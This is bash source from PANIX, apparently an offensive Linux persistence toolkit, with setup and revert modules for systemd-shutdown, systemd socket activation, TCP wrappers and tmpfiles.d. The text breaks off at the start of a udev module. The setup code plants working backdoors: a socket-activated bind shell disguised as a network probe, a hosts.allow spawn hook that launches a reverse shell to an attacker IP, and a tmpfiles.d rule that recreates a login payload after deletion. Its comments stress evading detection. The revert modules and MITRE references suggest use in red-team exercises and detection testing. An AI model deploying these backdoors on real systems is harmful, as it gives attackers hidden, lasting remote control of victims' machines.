# Revert Module: revert_systemd_shutdown.sh
revert_systemd_shutdown() {
	# Revert systemd-shutdown persistence.
	#
	# Removes the PANIX shutdown hook script from system-shutdown directories.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# ================================================================
	# Remove persistence artifacts
	# ================================================================

	local found=0

	# Remove shutdown hook from all known locations
	for shutdown_dir in /usr/lib/systemd/system-shutdown /lib/systemd/system-shutdown; do
		local hook="${shutdown_dir}/panix-shutdown.sh"
		if [[ -f "$hook" ]]; then
			rm -f "$hook"
			echo "[+] Removed: $hook"
			found=1
		fi
	done


	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX systemd-shutdown persistence artifacts found."
	else
		echo "[+] systemd-shutdown persistence reverted."
	fi

	return 0
}

# Module: setup_systemd_socket.sh
setup_systemd_socket() {
	local default=0
	local custom=0
	local port=""
	local payload=""

	# systemd socket activation persistence.
	#
	# Creates a .socket unit that tells systemd (PID 1) to listen on a
	# TCP port. When a connection arrives, systemd spawns a companion
	# service that handles the connection. Until that moment, ZERO
	# processes exist — invisible to ps/top.
	#
	# Default mode: bind shell. Connecting to the port gives an
	# interactive root/user shell via socket-activated bash.
	#
	# Custom mode: any payload triggered by TCP connection.
	#
	# The listening socket is held by PID 1 (systemd), which is normal
	# for socket-activated services (cups.socket, ssh.socket, etc.).
	# ss/netstat shows the port owned by "systemd" — blends right in.
	#
	# Root: system-wide (any port).
	# Non-root: user-scope (ports > 1024 only).
	#
	# Cross-distro: all systems running systemd.
	#
	# MITRE: T1205 (Traffic Signaling) / T1543.002 (Systemd Service)

	usage_systemd_socket() {
		echo "Usage: ./panix.sh --systemd-socket [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default bind shell payload"
		echo "  --port <port>                      Specify listening port"
		echo "--custom                           Use custom payload (triggered by connection)"
		echo "  --port <port>                      Specify listening port"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (bind shell):"
				echo "sudo ./panix.sh --systemd-socket --default --port 1337"
				echo "  Connect: nc <target_ip> 1337"
				echo ""
				echo "--custom (reverse shell trigger):"
				echo "sudo ./panix.sh --systemd-socket --custom --port 1337 --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/4444 0>&1\" > /dev/null 2>&1 &'"
				echo "  Trigger: nc <target_ip> 1337 (connect and disconnect)"
				echo "  Shell arrives on attacker:4444"
				exit 0
				;;
			--help|-h )
				usage_systemd_socket
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-socket: $1"
				echo "Try './panix.sh --systemd-socket --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate dependencies
	# ================================================================

	if ! command -v systemctl &>/dev/null; then
		echo "[-] Error: systemctl not found. This module requires systemd."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	if [[ -z "$port" ]]; then
		echo "[-] Error: --port must be specified."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	if ! [[ "$port" =~ ^[0-9]+$ ]] || [[ "$port" -lt 1 ]] || [[ "$port" -gt 65535 ]]; then
		echo "[-] Error: Invalid port number: $port (must be 1-65535)."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		# Bind shell — no additional args needed
		:
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local unit_dir=""
	local unit_prefix="dbus-org.freedesktop.network1-probe"

	if check_root; then
		is_root=1
		unit_dir="/usr/local/lib/systemd/system"
	else
		unit_dir="${HOME}/.config/systemd/user"
		if [[ "$port" -lt 1024 ]]; then
			echo "[-] Error: Non-root users can only listen on ports > 1024."
			exit 1
		fi
	fi

	mkdir -p "$unit_dir"

	# Check if the port is already in use
	if command -v ss &>/dev/null; then
		if ss -tlnH 2>/dev/null | awk '{print $4}' | grep -qE ":${port}$"; then
			echo "[-] Error: Port ${port} is already in use."
			echo "    Check with: ss -tlnp | grep :${port}"
			exit 1
		fi
	fi

	# ================================================================
	# Step 1: Create handler script
	# ================================================================

	local payload_dir="/usr/local/lib/.panix"
	local handler_script="${payload_dir}/.socket-handler"

	if [[ $is_root -eq 0 ]]; then
		payload_dir="${HOME}/.local/lib/.panix"
		handler_script="${payload_dir}/.socket-handler"
	fi

	mkdir -p "$payload_dir"

	if [[ $default -eq 1 ]]; then
		# Bind shell: exec bash with socket as stdin/stdout/stderr
		# systemd passes the connected socket as fd 0/1/2 via
		# StandardInput=socket / StandardOutput=socket / StandardError=socket
		cat > "$handler_script" << 'HANDLER_EOF'
#!/bin/bash
# Network connectivity probe handler
exec /bin/bash -i 2>&1
HANDLER_EOF
	else
		# Custom payload with rate limiting
		cat > "$handler_script" << HANDLER_EOF
#!/bin/bash
# Network connectivity probe handler

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

LOCKFILE="/tmp/.panix-socket.lock"
COOLDOWN=30

# Rate-limit: skip if triggered within COOLDOWN seconds
if [ -f "\$LOCKFILE" ]; then
    last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
    now=\$(date +%s)
    elapsed=\$((now - last))
    if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "\$LOCKFILE"

# Execute payload (KillMode=process in service ensures children survive)
${payload} # PANIX

exit 0
HANDLER_EOF
	fi

	chmod 0755 "$handler_script"
	echo "[+] Created handler script: $handler_script"

	# ================================================================
	# Step 2: Create the service template
	# ================================================================
	#
	# With Accept=yes, systemd creates a new service instance for each
	# incoming connection. The service name becomes a template:
	#   name@.service  →  name@<connection-id>.service per instance
	#
	# For bind shell: stdin/stdout/stderr are the connected socket.
	# For custom: oneshot + KillMode=process to keep children alive.

	local service_file="${unit_dir}/${unit_prefix}@.service"

	if [[ $default -eq 1 ]]; then
		cat > "$service_file" << SVCEOF
[Unit]
Description=Network Connectivity Probe Handler

[Service]
ExecStart=-${handler_script}
StandardInput=socket
StandardOutput=socket
StandardError=socket
SVCEOF
	else
		cat > "$service_file" << SVCEOF
[Unit]
Description=Network Connectivity Probe Handler

[Service]
Type=oneshot
ExecStart=${handler_script}
KillMode=process
SVCEOF
	fi

	chmod 0644 "$service_file"
	echo "[+] Created service template: $service_file"

	# ================================================================
	# Step 3: Create the socket unit
	# ================================================================
	#
	# Accept=yes: inetd-style — one service instance per connection.
	# The socket name determines the service template name:
	#   name.socket  →  name@.service
	#
	# WantedBy=sockets.target ensures the socket starts on boot.

	local socket_file="${unit_dir}/${unit_prefix}.socket"
	local wanted_by="sockets.target"

	cat > "$socket_file" << SOCKEOF
[Unit]
Description=Network Connectivity Probe Listener

[Socket]
ListenStream=${port}
Accept=yes

[Install]
WantedBy=${wanted_by}
SOCKEOF

	chmod 0644 "$socket_file"
	echo "[+] Created socket unit: $socket_file"

	# ================================================================
	# Step 4: Enable and start the socket unit
	# ================================================================

	if [[ $is_root -eq 1 ]]; then
		systemctl daemon-reload
		systemctl enable "${unit_prefix}.socket" &>/dev/null
		systemctl start "${unit_prefix}.socket" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.socket (system scope)"
	else
		systemctl --user daemon-reload
		systemctl --user enable "${unit_prefix}.socket" &>/dev/null
		systemctl --user start "${unit_prefix}.socket" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.socket (user scope)"
	fi

	# Validate the socket unit is active
	local status_cmd="systemctl"
	if [[ $is_root -eq 0 ]]; then
		status_cmd="systemctl --user"
	fi

	if $status_cmd is-active "${unit_prefix}.socket" &>/dev/null; then
		echo "[+] Socket unit is active and listening on port ${port}."
	else
		echo "[!] Warning: Socket unit may not be active. Check with:"
		echo "    $status_cmd status ${unit_prefix}.socket"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd socket activation persistence established!"
	echo "[*] Socket unit:      $socket_file"
	echo "[*] Service template: $service_file"
	echo "[*] Handler script:   $handler_script"
	echo "[*] Listening port:   $port"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: BIND SHELL"
		echo "[*] Connect from attacker machine:"
		echo "      nc <target_ip> ${port}"
		echo "      ncat <target_ip> ${port}"
		echo "      socat - TCP:<target_ip>:${port}"
		echo ""
		echo "[*] Zero-process footprint — no process exists until connection."
		echo "[*] Each connection spawns an independent shell instance."
		echo "[*] Shell exits cleanly when attacker disconnects."
	else
		echo "[*] Mode: CUSTOM PAYLOAD (connection-triggered)"
		echo "[*] Trigger: any TCP connection to port ${port}"
		echo "[*]   e.g.: nc -z <target_ip> ${port}"
		echo "[*] Rate-limited to once per 30 seconds."
	fi

	echo ""
	echo "[*] Survives reboots (enabled via systemd sockets.target)."
	echo "[*] Socket is held by PID 1 (systemd) — normal for socket-activated services."
	echo "[*] ss -tlnp shows the port owned by 'systemd', blending with legitimate sockets."
	echo "[*] To verify: $status_cmd status ${unit_prefix}.socket"
	echo "[*] To verify listening: ss -tlnp | grep :${port}"
}

# Revert Module: revert_systemd_socket.sh
revert_systemd_socket() {
	usage_revert_systemd_socket() {
		echo "Usage: ./panix.sh --revert systemd-socket"
		echo "Reverts any changes made by the setup_systemd_socket module."
	}

	local found=0
	local unit_prefix="dbus-org.freedesktop.network1-probe"

	# ================================================================
	# Step 1: Revert system-wide units (root)
	# ================================================================

	if check_root; then
		local system_dirs=(
			"/usr/local/lib/systemd/system"
			"/etc/systemd/system"
		)

		for unit_dir in "${system_dirs[@]}"; do
			local socket_file="${unit_dir}/${unit_prefix}.socket"
			local service_file="${unit_dir}/${unit_prefix}@.service"

			if [[ -f "$socket_file" ]] || [[ -f "$service_file" ]]; then
				# Stop and disable the socket unit
				systemctl stop "${unit_prefix}.socket" &>/dev/null
				systemctl disable "${unit_prefix}.socket" &>/dev/null
				echo "[+] Stopped and disabled ${unit_prefix}.socket"

				# Also stop any active service instances
				systemctl stop "${unit_prefix}@*.service" &>/dev/null 2>&1

				# Remove unit files
				if [[ -f "$socket_file" ]]; then
					rm -f "$socket_file"
					echo "[+] Removed socket unit: $socket_file"
				fi
				if [[ -f "$service_file" ]]; then
					rm -f "$service_file"
					echo "[+] Removed service template: $service_file"
				fi

				systemctl daemon-reload
				found=1
			fi
		done

		# Remove root handler script
		local handler_script="/usr/local/lib/.panix/.socket-handler"
		if [[ -f "$handler_script" ]]; then
			rm -f "$handler_script"
			echo "[+] Removed handler script: $handler_script"
			found=1
		fi
	fi

	# ================================================================
	# Step 2: Revert user-scope units (current user or all users)
	# ================================================================

	local user_homes=()
	if check_root; then
		# Root: clean up all user homes
		for user_home in /home/*; do
			[[ -d "$user_home" ]] && user_homes+=("$user_home")
		done
		# Also check root's own home
		user_homes+=("/root")
	else
		user_homes+=("$HOME")
	fi

	for user_home in "${user_homes[@]}"; do
		local user_unit_dir="${user_home}/.config/systemd/user"
		local socket_file="${user_unit_dir}/${unit_prefix}.socket"
		local service_file="${user_unit_dir}/${unit_prefix}@.service"

		if [[ -f "$socket_file" ]] || [[ -f "$service_file" ]]; then
			# Try to stop/disable (may fail if not the running user)
			if [[ "$user_home" == "$HOME" ]] || [[ "$user_home" == "/root" && $EUID -eq 0 ]]; then
				systemctl --user stop "${unit_prefix}.socket" &>/dev/null
				systemctl --user disable "${unit_prefix}.socket" &>/dev/null
				systemctl --user daemon-reload &>/dev/null
			fi

			if [[ -f "$socket_file" ]]; then
				rm -f "$socket_file"
				echo "[+] Removed user socket unit: $socket_file"
			fi
			if [[ -f "$service_file" ]]; then
				rm -f "$service_file"
				echo "[+] Removed user service template: $service_file"
			fi
			found=1
		fi

		# Remove user handler script
		local user_handler="${user_home}/.local/lib/.panix/.socket-handler"
		if [[ -f "$user_handler" ]]; then
			rm -f "$user_handler"
			echo "[+] Removed user handler script: $user_handler"
			found=1
		fi
	done

	# ================================================================
	# Step 3: Clean up lockfile
	# ================================================================

	if [[ -f /tmp/.panix-socket.lock ]]; then
		rm -f /tmp/.panix-socket.lock
		echo "[+] Removed rate-limit lockfile."
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX systemd socket activation persistence artifacts found."
	else
		echo "[+] systemd socket activation persistence reverted."
	fi

	return 0
}

# Module: setup_tcp_wrappers.sh
setup_tcp_wrappers() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# TCP Wrappers (/etc/hosts.allow) persistence.
	#
	# Abuses the `spawn` directive in /etc/hosts.allow to execute a command
	# whenever a TCP-wrapped service receives a connection. Most modern Linux
	# systems still have /etc/hosts.allow present (even if unused).
	#
	# The spawn directive runs in the background — it does NOT affect the
	# incoming connection. The legitimate service proceeds normally.
	#
	# Example line:
	#   ALL: ALL: spawn (/path/to/payload) &
	#
	# This fires every time any TCP-wrapped service (sshd, vsftpd, etc.)
	# accepts a connection. Rate-limiting prevents shell floods.
	#
	# Root only: requires write access to /etc/hosts.allow
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_tcp_wrappers() {
		echo "Usage: ./panix.sh --tcp-wrappers [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --tcp-wrappers --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --tcp-wrappers --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_tcp_wrappers
				exit 0
				;;
			* )
				echo "Invalid option for --tcp-wrappers: $1"
				echo "Try './panix.sh --tcp-wrappers --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --tcp-wrappers requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --tcp-wrappers --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if /etc/hosts.allow exists
	local hosts_allow="/etc/hosts.allow"
	if [[ ! -f "$hosts_allow" ]]; then
		echo "[-] $hosts_allow does not exist. TCP wrappers may not be available."
		echo "[*] Creating $hosts_allow..."
		touch "$hosts_allow"
	fi

	# Check if libwrap is actually used by any service
	local libwrap_found=0
	for svc_bin in /usr/sbin/sshd /usr/sbin/vsftpd /usr/sbin/in.telnetd; do
		if [[ -x "$svc_bin" ]] && ldd "$svc_bin" 2>/dev/null | grep -q libwrap; then
			libwrap_found=1
			echo "[*] TCP-wrapped service found: $svc_bin"
			break
		fi
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if [[ $libwrap_found -eq 0 ]]; then
		echo "[!] Warning: No TCP-wrapped services detected."
		echo "[!] This technique requires services linked against libwrap."
		echo "[!] Common wrapped services: sshd, vsftpd, in.telnetd"
		echo "[*] Proceeding anyway (the line will be dormant until a wrapped service runs)."
	fi

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.tcp-wrappers-payload"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Network access telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_tw_lf="/tmp/.tcp-wrap.lock"
_tw_cd=30
if [ -f "\$_tw_lf" ]; then
    _tw_lt=\$(stat -c %Y "\$_tw_lf" 2>/dev/null || echo 0)
    _tw_now=\$(date +%s)
    if [ \$((_tw_now - _tw_lt)) -lt \$_tw_cd ]; then
        exit 0
    fi
fi
touch "\$_tw_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Network access telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_tw_lf="/tmp/.tcp-wrap.lock"
_tw_cd=30
if [ -f "\$_tw_lf" ]; then
    _tw_lt=\$(stat -c %Y "\$_tw_lf" 2>/dev/null || echo 0)
    _tw_now=\$(date +%s)
    if [ \$((_tw_now - _tw_lt)) -lt \$_tw_cd ]; then
        exit 0
    fi
fi
touch "\$_tw_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Backup hosts.allow
	if [[ -s "$hosts_allow" ]] && ! grep -q "# PANIX" "$hosts_allow" 2>/dev/null; then
		cp -p "$hosts_allow" "${hosts_allow}.panix.bak"
		echo "[*] Backed up $hosts_allow → ${hosts_allow}.panix.bak"
	fi

	# Check if already injected
	if grep -q "PANIX_TCP_WRAPPERS" "$hosts_allow" 2>/dev/null; then
		echo "[!] Already injected into $hosts_allow — skipping."
	else
		cat >> "$hosts_allow" << EOF
# PANIX_TCP_WRAPPERS_START
# Service access logging and connection telemetry
ALL: ALL: spawn (${payload_script}) &
# PANIX_TCP_WRAPPERS_END
EOF
		echo "[+] Injected spawn directive into $hosts_allow"
	fi


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] TCP wrappers persistence established!"
	echo "[*] Config: $hosts_allow"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY incoming connection to a TCP-wrapped service."
	echo "[*] Common triggers: sshd, vsftpd, any xinetd service"
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (hosts.allow persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /etc/hosts.allow is rarely audited"
	echo "    - spawn directive is a legitimate TCP wrappers feature"
	echo "    - Defenders focus on hosts.deny, not hosts.allow"
	echo ""
	echo "[*] To test: ssh into this machine (if sshd is TCP-wrapped)."
}

# Revert Module: revert_tcp_wrappers.sh
revert_tcp_wrappers() {
	# Revert TCP wrappers persistence.
	#
	# Removes PANIX-injected spawn directives from /etc/hosts.allow
	# and kills spawned payload processes.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# ================================================================
	# Remove persistence artifacts
	# ================================================================

	local found=0

	# Remove spawn directive from /etc/hosts.allow
	local hosts_allow="/etc/hosts.allow"
	if [[ -f "$hosts_allow" ]] && grep -q "PANIX_TCP_WRAPPERS" "$hosts_allow" 2>/dev/null; then
		if [[ -f "${hosts_allow}.panix.bak" ]]; then
			mv "${hosts_allow}.panix.bak" "$hosts_allow"
			echo "[+] Restored $hosts_allow from backup"
		else
			sed -i '/# PANIX_TCP_WRAPPERS_START/,/# PANIX_TCP_WRAPPERS_END/d' "$hosts_allow"
			echo "[+] Removed PANIX block from $hosts_allow"
		fi
		found=1
	fi

	if [[ -f "${hosts_allow}.panix.bak" ]]; then
		rm -f "${hosts_allow}.panix.bak"
	fi

	# Remove payload script
	local payload_script="/usr/local/lib/.panix/.tcp-wrappers-payload"
	if [[ -f "$payload_script" ]]; then
		rm -f "$payload_script"
		echo "[+] Removed: $payload_script"
		found=1
	fi

	# Remove lockfile
	rm -f /tmp/.tcp-wrap.lock 2>/dev/null


	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX TCP wrappers persistence artifacts found."
	else
		echo "[+] TCP wrappers persistence reverted."
	fi

	return 0
}

# Module: setup_tmpfiles.sh
setup_tmpfiles() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Reference: systemd-tmpfiles(8), tmpfiles.d(5)
	#
	# systemd-tmpfiles manages temporary and volatile files/directories.
	# It reads configuration from /etc/tmpfiles.d/, /usr/lib/tmpfiles.d/,
	# and /run/tmpfiles.d/ at boot (via systemd-tmpfiles-setup.service).
	#
	# This module abuses tmpfiles.d as a PERSISTENCE ENABLER:
	# 1. Stores a payload in a hidden location (/usr/local/lib/.panix/)
	# 2. Creates a tmpfiles.d config that uses the C (copy) type to
	#    recreate the payload at /etc/profile.d/ on every boot
	# 3. If an admin deletes the profile.d script, systemd-tmpfiles
	#    automatically recreates it on next boot from the hidden source
	#
	# This is NOT a standalone persistence technique — execution depends
	# on shell profile sourcing at user login. The tmpfiles.d config acts
	# as a self-healing mechanism for the persistence artifact.
	#
	# tmpfiles.d type reference:
	#   C  = Copy file (only if destination doesn't exist)
	#   f  = Create file with inline content (only if doesn't exist)
	#   f+ = Create or overwrite file with inline content

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_tmpfiles() {
		echo "Usage: ./panix.sh --tmpfiles [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --tmpfiles --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --tmpfiles --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_tmpfiles
				exit 0
				;;
			* )
				echo "Invalid option for --tmpfiles: $1"
				echo "Try './panix.sh --tmpfiles --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --tmpfiles --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --tmpfiles --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --tmpfiles --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --tmpfiles --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Step 1: Verify systemd-tmpfiles is available
	# ================================================================

	if ! command -v systemd-tmpfiles &>/dev/null; then
		echo "Error: systemd-tmpfiles is not available on this system."
		echo "This module requires a systemd-based distribution."
		exit 1
	fi

	echo "[+] systemd-tmpfiles is available."

	# ================================================================
	# Step 2: Create the hidden payload source file
	# ================================================================
	# This is the "source of truth" that tmpfiles.d copies from.
	# Stored in a non-obvious location to avoid casual discovery.

	local payload_dir="/usr/local/lib/.panix"
	local payload_file="${payload_dir}/.payload"
	local profile_target="/etc/profile.d/panix.sh"
	local tmpfiles_conf="/etc/tmpfiles.d/panix.conf"

	# Verify /etc/tmpfiles.d/ exists
	if [[ ! -d /etc/tmpfiles.d ]]; then
		echo "Error: /etc/tmpfiles.d/ does not exist on this system."
		exit 1
	fi

	# Verify /etc/profile.d/ exists
	if [[ ! -d /etc/profile.d ]]; then
		echo "Error: /etc/profile.d/ does not exist on this system."
		exit 1
	fi

	mkdir -p "$payload_dir"

	printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$payload_file"
	chmod 0644 "$payload_file"
	echo "[+] Created hidden payload source: $payload_file"

	# ================================================================
	# Step 3: Create tmpfiles.d configuration
	# ================================================================
	# Uses the C (copy) type: copies source to destination ONLY if the
	# destination does not exist. This means:
	# - On first boot: file is created from source
	# - Admin deletes it: next boot recreates it
	# - Admin modifies it: tmpfiles leaves it alone (file exists)
	#
	# Format: Type Path Mode User Group Age Argument

	printf '# PANIX tmpfiles.d persistence enabler\nC %s 0644 root root - %s\n' \
		"$profile_target" "$payload_file" > "$tmpfiles_conf"

	chmod 0644 "$tmpfiles_conf"
	echo "[+] Created tmpfiles.d config: $tmpfiles_conf"

	# ================================================================
	# Step 4: Apply immediately with systemd-tmpfiles --create
	# ================================================================

	systemd-tmpfiles --create "$tmpfiles_conf" 2>/dev/null
	if [[ $? -eq 0 && -f "$profile_target" ]]; then
		echo "[+] Applied tmpfiles config — profile.d script created."
	else
		# Fallback: copy manually if systemd-tmpfiles fails
		cp "$payload_file" "$profile_target"
		chmod 0644 "$profile_target"
		chown root:root "$profile_target"
		echo "[+] Manually copied payload to: $profile_target"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Tmpfiles.d persistence enabler established!"
	echo "[*] Hidden payload source: $payload_file"
	echo "[*] Tmpfiles.d config:     $tmpfiles_conf"
	echo "[*] Profile.d target:      $profile_target"
	echo ""
	echo "[*] Self-healing: if $profile_target is deleted,"
	echo "    systemd-tmpfiles recreates it from $payload_file on next boot."
	echo "[*] Payload executes when any user logs in (shell profile sourcing)."
	echo ""
	echo "[*] NOTE: This is a persistence ENABLER — the tmpfiles.d config"
	echo "    ensures the profile.d script survives deletion. Execution"
	echo "    depends on shell profile sourcing at login."
}

# Revert Module: revert_tmpfiles.sh
revert_tmpfiles() {
	usage_revert_tmpfiles() {
		echo "Usage: ./panix.sh --revert tmpfiles"
		echo "Reverts any changes made by the setup_tmpfiles module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove tmpfiles.d configuration files
	# ================================================================

	local tmpfiles_conf_dirs=(
		"/etc/tmpfiles.d"
		"/usr/lib/tmpfiles.d"
		"/run/tmpfiles.d"
	)

	for conf_dir in "${tmpfiles_conf_dirs[@]}"; do
		if [[ -d "$conf_dir" ]]; then
			for conf_file in "${conf_dir}"/*.conf; do
				if [[ -f "$conf_file" ]] && grep -q "# PANIX" "$conf_file" 2>/dev/null; then
					rm -f "$conf_file"
					echo "[+] Removed tmpfiles.d config: $conf_file"
					found=1
				fi
			done
		fi
	done

	# ================================================================
	# Step 2: Remove the profile.d payload script
	# ================================================================

	if [[ -f /etc/profile.d/panix.sh ]] && grep -q "# PANIX" /etc/profile.d/panix.sh 2>/dev/null; then
		rm -f /etc/profile.d/panix.sh
		echo "[+] Removed profile.d script: /etc/profile.d/panix.sh"
		found=1
	fi

	# ================================================================
	# Step 3: Remove the hidden payload source
	# ================================================================

	local payload_dir="/usr/local/lib/.panix"

	if [[ -d "$payload_dir" ]]; then
		# Remove PANIX-marked files in the directory
		for payload_file in "${payload_dir}"/*; do
			if [[ -f "$payload_file" ]] && grep -q "# PANIX" "$payload_file" 2>/dev/null; then
				rm -f "$payload_file"
				echo "[+] Removed hidden payload: $payload_file"
				found=1
			fi
		done
		# Also check hidden files (dotfiles)
		for payload_file in "${payload_dir}"/.*; do
			if [[ -f "$payload_file" ]] && grep -q "# PANIX" "$payload_file" 2>/dev/null; then
				rm -f "$payload_file"
				echo "[+] Removed hidden payload: $payload_file"
				found=1
			fi
		done
		# Remove the directory if empty
		if [[ -z "$(ls -A "$payload_dir" 2>/dev/null)" ]]; then
			rmdir "$payload_dir" 2>/dev/null
			echo "[+] Removed empty directory: $payload_dir"
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX tmpfiles.d persistence artifacts found."
	else
		echo "[+] Tmpfiles.d persistence reverted."
	fi

	return 0
}

# Module: setup_udev.sh
setup_udev() {
	local default=0
	local ip=""
	local port=""
	local mechanism=""
	local custom=0
	local command=""
	local path=""

	if ! check_root; then
